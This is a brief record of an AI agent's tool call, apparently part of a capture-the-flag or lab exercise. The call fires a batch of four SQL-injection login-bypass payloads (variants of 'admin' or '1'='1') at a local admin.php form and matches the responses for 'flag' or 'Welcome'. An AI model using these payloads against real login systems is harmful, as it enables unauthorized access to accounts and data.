# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"{{params(p)}}","username":"{{params(u)::row}}"},"fuzztag":true,"keyword":"Invalid","max-body-size":2048,"max-requests":4,"method":"POST","regexp-match":"Invalid|Welcome|Admin|flag","url":"http://127.0.0.1:32874/admin.php","variables":{"p":["x","x","x","x"],"u":["admin' or '1'='1","admin' or '1'='1' -- ","admin' OR 1=1#","admin\" or \"1\"=\"1"]}},"identifier":"login_bypass_batch2"}
```

